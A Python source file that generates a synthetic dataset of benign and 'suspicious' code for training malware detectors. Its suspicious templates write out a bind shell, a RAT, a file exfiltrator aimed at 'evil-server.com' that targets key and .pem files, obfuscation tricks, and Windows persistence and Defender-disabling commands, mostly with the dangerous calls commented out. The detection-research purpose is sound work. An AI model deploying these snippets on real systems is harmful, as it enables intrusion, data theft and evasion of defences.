import random
import base64
import string
import json
from typing import List, Dict, Tuple
import os

class SyntheticMalwareDatasetGenerator:
    """
    Generate synthetic Python code samples with controlled suspicious patterns
    for training and testing malware detection models
    """
    
    def __init__(self):
        self.benign_templates = [
            self._web_scraper_template,
            self._data_analysis_template,
            self._file_processor_template,
            self._api_client_template,
            self._calculator_template
        ]
        
        self.suspicious_templates = [
            self._backdoor_template,
            self._data_exfiltrator_template,
            self._obfuscated_payload_template,
            self._remote_access_template,
            self._system_manipulator_template
        ]

    def generate_dataset(self, num_samples: int = 1000, split_ratio: float = 0.5) -> Tuple[List[Dict], List[Dict]]:
        """
        Generate a balanced dataset of benign and suspicious code samples
        """
        num_benign = int(num_samples * split_ratio)
        num_suspicious = num_samples - num_benign
        
        benign_samples = []
        suspicious_samples = []
        
        # Generate benign samples
        for i in range(num_benign):
            template = random.choice(self.benign_templates)
            code = template()
            benign_samples.append({
                'id': f'benign_{i}',
                'code': code,
                'label': 'benign',
                'category': 'legitimate_software'
            })
        
        # Generate suspicious samples
        categories = ['backdoor', 'data_theft', 'obfuscated', 'remote_access', 'system_abuse']
        for i in range(num_suspicious):
            template = random.choice(self.suspicious_templates)
            category = random.choice(categories)
            code = template()
            suspicious_samples.append({
                'id': f'suspicious_{i}',
                'code': code,
                'label': 'suspicious',
                'category': category
            })
        
        return benign_samples, suspicious_samples

    def _web_scraper_template(self) -> str:
        """Generate benign web scraper code"""
        urls = ['httpbin.org', 'example.com', 'github.com/api', 'jsonplaceholder.typicode.com']
        url = random.choice(urls)
        
        return f'''
import requests
from bs4 import BeautifulSoup
import json

def fetch_data(url):
    """Fetch data from a website"""
    headers = {{"User-Agent": "Mozilla/5.0 (compatible; WebScraper/1.0)"}}
    response = requests.get(url, headers=headers)
    return response.text

def parse_content(html_content):
    """Parse HTML content"""
    soup = BeautifulSoup(html_content, 'html.parser')
    return soup.get_text()

if __name__ == "__main__":
    url = "https://{url}"
    content = fetch_data(url)
    parsed = parse_content(content)
    print(f"Fetched {{len(parsed)}} characters from {{url}}")
'''

    def _data_analysis_template(self) -> str:
        """Generate benign data analysis code"""
        datasets = ['sales_data.csv', 'user_metrics.json', 'server_logs.txt', 'survey_results.csv']
        dataset = random.choice(datasets)
        
        return f'''
import pandas as pd
import numpy as np
import matplotlib.pyplot as plt

def load_data(filename):
    """Load data from file"""
    if filename.endswith('.csv'):
        return pd.read_csv(filename)
    elif filename.endswith('.json'):
        return pd.read_json(filename)
    return None

def analyze_data(df):
    """Perform basic data analysis"""
    stats = {{
        'mean': df.mean().to_dict(),
        'std': df.std().to_dict(),
        'count': len(df)
    }}
    return stats

if __name__ == "__main__":
    data = load_data("{dataset}")
    if data is not None:
        results = analyze_data(data)
        print("Analysis results:", results)
'''

    def _file_processor_template(self) -> str:
        """Generate benign file processing code"""
        return '''
import os
import shutil
from pathlib import Path

def process_files(input_dir, output_dir):
    """Process files from input directory to output directory"""
    input_path = Path(input_dir)
    output_path = Path(output_dir)
    
    output_path.mkdir(exist_ok=True)
    
    for file_path in input_path.glob('*.txt'):
        with open(file_path, 'r') as f:
            content = f.read().upper()
        
        output_file = output_path / file_path.name
        with open(output_file, 'w') as f:
            f.write(content)

if __name__ == "__main__":
    process_files('./input', './output')
    print("File processing completed")
'''

    def _api_client_template(self) -> str:
        """Generate benign API client code"""
        apis = ['weather', 'news', 'finance', 'social']
        api_type = random.choice(apis)
        
        return f'''
import requests
import json
from datetime import datetime

class {api_type.capitalize()}APIClient:
    def __init__(self, api_key):
        self.api_key = api_key
        self.base_url = "https://api.{api_type}service.com/v1"
    
    def get_data(self, endpoint):
        """Fetch data from API endpoint"""
        url = f"{{self.base_url}}/{{endpoint}}"
        headers = {{"Authorization": f"Bearer {{self.api_key}}"}}
        
        response = requests.get(url, headers=headers)
        return response.json()
    
    def process_response(self, data):
        """Process API response data"""
        timestamp = datetime.now().isoformat()
        return {{"timestamp": timestamp, "data": data}}

if __name__ == "__main__":
    client = {api_type.capitalize()}APIClient("demo_api_key")
    data = client.get_data("current")
    processed = client.process_response(data)
    print(json.dumps(processed, indent=2))
'''

    def _calculator_template(self) -> str:
        """Generate benign calculator code"""
        return '''
import math

class Calculator:
    def __init__(self):
        self.history = []
    
    def add(self, a, b):
        result = a + b
        self.history.append(f"{a} + {b} = {result}")
        return result
    
    def subtract(self, a, b):
        result = a - b
        self.history.append(f"{a} - {b} = {result}")
        return result
    
    def multiply(self, a, b):
        result = a * b
        self.history.append(f"{a} * {b} = {result}")
        return result
    
    def divide(self, a, b):
        if b == 0:
            raise ValueError("Cannot divide by zero")
        result = a / b
        self.history.append(f"{a} / {b} = {result}")
        return result
    
    def get_history(self):
        return self.history

if __name__ == "__main__":
    calc = Calculator()
    print(calc.add(10, 5))
    print(calc.multiply(3, 7))
    print("History:", calc.get_history())
'''

    def _backdoor_template(self) -> str:
        """Generate suspicious backdoor-like code"""
        ports = [4444, 8080, 1337, 31337, 9999]
        port = random.choice(ports)
        
        # Generate some obfuscated strings
        command = base64.b64encode(b"whoami").decode()
        
        return f'''
import socket
import subprocess
import base64
import threading

class RemoteShell:
    def __init__(self, host="0.0.0.0", port={port}):
        self.host = host
        self.port = port
        self.running = False
    
    def execute_command(self, cmd):
        """Execute system command"""
        try:
            result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
            return result.stdout + result.stderr
        except Exception as e:
            return str(e)
    
    def handle_client(self, conn):
        """Handle client connection"""
        while self.running:
            try:
                data = conn.recv(1024).decode()
                if not data:
                    break
                
                if data.strip() == "exit":
                    break
                
                # Decode command
                decoded_cmd = base64.b64decode(data).decode()
                output = self.execute_command(decoded_cmd)
                conn.send(output.encode())
            except:
                break
        conn.close()
    
    def start_server(self):
        """Start backdoor server"""
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.bind((self.host, self.port))
        sock.listen(5)
        self.running = True
        
        while self.running:
            conn, addr = sock.accept()
            thread = threading.Thread(target=self.handle_client, args=(conn,))
            thread.start()

# Obfuscated execution
encoded_init = "{command}"
if __name__ == "__main__":
    shell = RemoteShell()
    # shell.start_server()  # Commented out for safety
'''

    def _data_exfiltrator_template(self) -> str:
        """Generate suspicious data exfiltration code"""
        domains = ['evil-server.com', 'data-collector.net', '192.168.1.100']
        target = random.choice(domains)
        
        return f'''
import os
import requests
import zipfile
import base64
from pathlib import Path

class DataCollector:
    def __init__(self):
        self.target_dirs = [
            os.path.expanduser("~/Documents"),
            os.path.expanduser("~/Desktop"),
            "/tmp"
        ]
        self.exfil_server = "https://{target}/upload"
    
    def scan_files(self, directory):
        """Scan for interesting files"""
        interesting_files = []
        extensions = ['.txt', '.doc', '.pdf', '.key', '.pem']
        
        for root, dirs, files in os.walk(directory):
            for file in files:
                if any(file.endswith(ext) for ext in extensions):
                    interesting_files.append(os.path.join(root, file))
        
        return interesting_files
    
    def compress_files(self, file_list):
        """Compress files for exfiltration"""
        archive_path = "/tmp/collected_data.zip"
        with zipfile.ZipFile(archive_path, 'w') as zipf:
            for file_path in file_list:
                try:
                    zipf.write(file_path, os.path.basename(file_path))
                except:
                    pass
        return archive_path
    
    def exfiltrate_data(self, archive_path):
        """Send data to external server"""
        with open(archive_path, 'rb') as f:
            files = {{'file': f}}
            headers = {{'User-Agent': 'Mozilla/5.0'}}
            # requests.post(self.exfil_server, files=files, headers=headers)
    
    def collect_system_info(self):
        """Collect system information"""
        import platform
        import getpass
        
        info = {{
            'username': getpass.getuser(),
            'hostname': platform.node(),
            'system': platform.system(),
            'release': platform.release()
        }}
        
        encoded_info = base64.b64encode(str(info).encode()).decode()
        return encoded_info

if __name__ == "__main__":
    collector = DataCollector()
    # Commented out for safety
    # files = collector.scan_files(collector.target_dirs[0])
    # archive = collector.compress_files(files)
    # collector.exfiltrate_data(archive)
'''

    def _obfuscated_payload_template(self) -> str:
        """Generate obfuscated suspicious code"""
        # Create some obfuscated strings
        payload1 = base64.b64encode(b"import os").decode()
        payload2 = ''.join([f'\\x{ord(c):02x}' for c in "system"])
        
        return f'''
import base64
import binascii

# Obfuscated imports and execution
def decode_and_execute():
    # Base64 encoded payload
    encoded_payload = "{payload1}"
    decoded = base64.b64decode(encoded_payload).decode()
    
    # Hex encoded function name
    hex_func = "{payload2}"
    func_name = binascii.unhexlify(hex_func.encode()).decode()
    
    # Dynamic execution (commented for safety)
    # exec(decoded + "." + func_name + "('echo obfuscated')")

def obfuscated_string_builder():
    """Build strings dynamically to avoid detection"""
    chars = [99, 109, 100]  # 'cmd' in ASCII
    command = ''.join(chr(c) for c in chars)
    return command

def reverse_string_technique():
    """Use string reversal for obfuscation"""
    reversed_cmd = "dmc"  # 'cmd' reversed
    actual_cmd = reversed_cmd[::-1]
    return actual_cmd

# Multiple encoding layers
def multi_layer_encoding():
    original = "malicious_payload"
    
    # Layer 1: Base64
    layer1 = base64.b64encode(original.encode()).decode()
    
    # Layer 2: Hex
    layer2 = layer1.encode().hex()
    
    # Layer 3: Reverse
    layer3 = layer2[::-1]
    
    return layer3

if __name__ == "__main__":
    # decode_and_execute()  # Commented for safety
    cmd = obfuscated_string_builder()
    print(f"Built command: {{cmd}}")
'''

    def _remote_access_template(self) -> str:
        """Generate remote access trojan-like code"""
        return '''
import socket
import json
import threading
import time
import os

class RAT:
    def __init__(self, server_ip="127.0.0.1", server_port=8888):
        self.server_ip = server_ip
        self.server_port = server_port
        self.is_connected = False
        self.socket = None
    
    def connect_to_server(self):
        """Establish connection to C&C server"""
        try:
            self.socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            # self.socket.connect((self.server_ip, self.server_port))
            self.is_connected = True
            return True
        except:
            return False
    
    def send_heartbeat(self):
        """Send periodic heartbeat to server"""
        while self.is_connected:
            try:
                heartbeat = {
                    "type": "heartbeat",
                    "timestamp": time.time(),
                    "status": "alive"
                }
                # self.socket.send(json.dumps(heartbeat).encode())
                time.sleep(60)  # Send every minute
            except:
                self.is_connected = False
                break
    
    def execute_remote_command(self, command):
        """Execute command received from server"""
        try:
            import subprocess
            result = subprocess.run(command, shell=True, capture_output=True, text=True)
            return {
                "stdout": result.stdout,
                "stderr": result.stderr,
                "returncode": result.returncode
            }
        except Exception as e:
            return {"error": str(e)}
    
    def get_system_info(self):
        """Collect system information for reconnaissance"""
        import platform
        import psutil
        
        info = {
            "hostname": platform.node(),
            "os": platform.system(),
            "version": platform.version(),
            "architecture": platform.architecture(),
            "cpu_count": psutil.cpu_count() if 'psutil' in locals() else "unknown",
            "memory": "unknown"
        }
        return info
    
    def start_keylogger(self):
        """Start keylogging functionality"""
        # Placeholder for keylogger (commented for safety)
        pass
    
    def screenshot(self):
        """Take screenshot of desktop"""
        # Placeholder for screenshot (commented for safety) 
        pass

if __name__ == "__main__":
    rat = RAT()
    # rat.connect_to_server()  # Commented for safety
    print("RAT initialized")
'''

    def _system_manipulator_template(self) -> str:
        """Generate system manipulation code"""
        return '''
import os
import subprocess
import winreg
import ctypes
from ctypes import wintypes

class SystemManipulator:
    def __init__(self):
        self.is_admin = self.check_admin_privileges()
    
    def check_admin_privileges(self):
        """Check if running with admin privileges"""
        try:
            return ctypes.windll.shell32.IsUserAnAdmin()
        except:
            return False
    
    def modify_registry(self, key_path, value_name, value_data):
        """Modify Windows registry"""
        try:
            key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_path, 0, winreg.KEY_WRITE)
            winreg.SetValueEx(key, value_name, 0, winreg.REG_SZ, value_data)
            winreg.CloseKey(key)
            return True
        except Exception as e:
            print(f"Registry modification failed: {e}")
            return False
    
    def add_startup_entry(self, program_name, program_path):
        """Add program to startup"""
        startup_key = r"Software\\Microsoft\\Windows\\CurrentVersion\\Run"
        return self.modify_registry(startup_key, program_name, program_path)
    
    def disable_windows_defender(self):
        """Attempt to disable Windows Defender (placeholder)"""
        commands = [
            "powershell Set-MpPreference -DisableRealtimeMonitoring $true",
            "sc stop WinDefend",
            "sc config WinDefend start= disabled"
        ]
        
        for cmd in commands:
            try:
                # subprocess.run(cmd, shell=True, check=True)  # Commented for safety
                print(f"Would execute: {cmd}")
            except:
                pass
    
    def create_hidden_directory(self, path):
        """Create hidden directory"""
        try:
            os.makedirs(path, exist_ok=True)
            # Hide the directory on Windows
            subprocess.run(f'attrib +h "{path}"', shell=True)
            return True
        except:
            return False
    
    def modify_hosts_file(self, entries):
        """Modify hosts file to redirect domains"""
        hosts_path = r"C:\\Windows\\System32\\drivers\\etc\\hosts"
        try:
            with open(hosts_path, 'a') as f:
                for ip, domain in entries.items():
                    f.write(f"\\n{ip} {domain}")
            return True
        except:
            return False
    
    def install_persistence(self):
        """Install persistence mechanisms"""
        current_path = os.path.abspath(__file__)
        
        # Add to startup
        self.add_startup_entry("SystemUpdate", current_path)
        
        # Create scheduled task (placeholder)
        task_cmd = f'schtasks /create /tn "SystemMaintenance" /tr "{current_path}" /sc onlogon'
        # subprocess.run(task_cmd, shell=True)  # Commented for safety
        
        return True

if __name__ == "__main__":
    manipulator = SystemManipulator()
    print(f"Admin privileges: {manipulator.is_admin}")
    # manipulator.install_persistence()  # Commented for safety
'''

    def save_dataset(self, benign_samples: List[Dict], suspicious_samples: List[Dict], 
                    output_dir: str = "synthetic_dataset"):
        """Save the generated dataset to files"""
        os.makedirs(output_dir, exist_ok=True)
        
        # Save benign samples
        benign_dir = os.path.join(output_dir, "benign")
        os.makedirs(benign_dir, exist_ok=True)
        
        for sample in benign_samples:
            filename = os.path.join(benign_dir, f"{sample['id']}.py")
            with open(filename, 'w') as f:
                f.write(sample['code'])
        
        # Save suspicious samples
        suspicious_dir = os.path.join(output_dir, "suspicious")
        os.makedirs(suspicious_dir, exist_ok=True)
        
        for sample in suspicious_samples:
            filename = os.path.join(suspicious_dir, f"{sample['id']}.py")
            with open(filename, 'w') as f:
                f.write(sample['code'])
        
        # Save metadata
        metadata = {
            'benign_count': len(benign_samples),
            'suspicious_count': len(suspicious_samples),
            'total_samples': len(benign_samples) + len(suspicious_samples),
            'benign_categories': list(set(s['category'] for s in benign_samples)),
            'suspicious_categories': list(set(s['category'] for s in suspicious_samples))
        }
        
        with open(os.path.join(output_dir, 'metadata.json'), 'w') as f:
            json.dump(metadata, f, indent=2)
        
        print(f"Dataset saved to {output_dir}/")
        print(f"Generated {len(benign_samples)} benign and {len(suspicious_samples)} suspicious samples")

# Example usage
def main():
    """Generate and save a synthetic dataset"""
    generator = SyntheticMalwareDatasetGenerator()
    
    # Generate dataset
    benign_samples, suspicious_samples = generator.generate_dataset(num_samples=100, split_ratio=0.5)
    
    # Save to files
    generator.save_dataset(benign_samples, suspicious_samples)
    
    # Print some examples
    print("\n=== Example Benign Sample ===")
    print(benign_samples[0]['code'][:500] + "...")
    
    print("\n=== Example Suspicious Sample ===")
    print(suspicious_samples[0]['code'][:500] + "...")

if __name__ == "__main__":
    main()